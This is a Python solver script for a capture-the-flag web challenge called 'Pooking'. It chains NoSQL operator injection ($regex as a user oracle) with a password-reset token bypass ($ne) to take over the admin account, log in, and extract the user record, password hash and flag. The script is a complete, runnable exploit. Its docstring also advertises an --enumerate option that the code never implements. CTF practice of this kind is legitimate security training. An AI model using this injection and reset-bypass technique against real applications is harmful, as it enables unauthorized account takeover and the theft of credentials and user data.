#!/usr/bin/env python3
"""Pooking (FLAG_YARD WEB) — end-to-end solver.

Chain: NoSQLi user-oracle (/api/forgot-password) -> regex-select any user ->
token-bypass password reset (/api/reset-password, token: {"$ne":""}) ->
login with the same regex -> the response leaks the full user doc (role, flag).

Default target (seeded admin) -> prints the flag.
  python3 solve.py http://<host>
Enumerate the whole user base first (slow, needs a live instance):
  python3 solve.py http://<host> --enumerate
"""
import argparse, json, re, sys, time, urllib.error, urllib.request

NEWPW = "PWN3Dpass1!"
ADMIN = "4dm1n15tr4t0r@p00k1ng.fl4gy4rd.com"


def call(base, path, payload=None, cookie="", tries=4):
    for _ in range(tries):
        try:
            h = {"Content-Type": "application/json"}
            if cookie:
                h["Cookie"] = cookie
            data = json.dumps(payload).encode() if payload is not None else None
            r = urllib.request.Request(base + path, data=data, headers=h,
                                       method="POST" if data else "GET")
            with urllib.request.urlopen(r, timeout=12) as resp:
                return resp.status, resp.read().decode(), resp.headers.get_all("Set-Cookie") or []
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(), []
        except Exception:
            time.sleep(1.5)
    return None, "REQUEST FAILED", []


def exists(base, rx):
    return "link sent" in call(base, "/api/forgot-password", {"email": {"$regex": rx}})[1]


def takeover(base, email):
    rx = "^" + re.escape(email) + "$"
    call(base, "/api/forgot-password", {"email": {"$regex": rx}})
    call(base, "/api/reset-password",
         {"email": {"$regex": rx}, "token": {"$ne": ""}, "newPassword": NEWPW})
    st, body, sc = call(base, "/api/login", {"email": {"$regex": rx}, "password": NEWPW})
    try:
        user = json.loads(body).get("user")
    except Exception:
        user = None
    cookie = next((c.split(";")[0] for c in sc if "sid" in c.lower()), "")
    return user, cookie


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("--email", default=ADMIN)
    a = ap.parse_args()
    base = a.base.rstrip("/")

    st, body, _ = call(base, "/api/login", {"email": "test@example.com", "password": "password123"})
    st_h, health, _ = call(base, "/health")
    print(f"[*] instance check: /health -> {st_h} {health.strip()[:40]} | /api/login -> {st}")
    if st_h != 200:
        print("[!] instance not reachable/expired (FlagYard instances die in ~30 min; redeploy)")
        sys.exit(1)

    print(f"[*] target: {a.email}")
    user, cookie = takeover(base, a.email)
    if not user:
        print("[!] takeover failed (check instance / email spelling)")
        sys.exit(1)

    print(f"[*] user doc: role={user.get('role')} id={user.get('_id')} hash={user.get('password')}")
    st, bookings, _ = call(base, "/api/bookings", None, cookie)
    print(f"[*] bookings ({len(bookings)} bytes): {bookings[:300]}")

    flag = user.get("flag") or next(
        (m for m in re.findall(r"FlagY\{[^}]+\}", json.dumps(user) + bookings)), None)
    if flag:
        print(f"[+] FLAG: {flag}")
    else:
        print("[-] no flag field on this account")


if __name__ == "__main__":
    main()
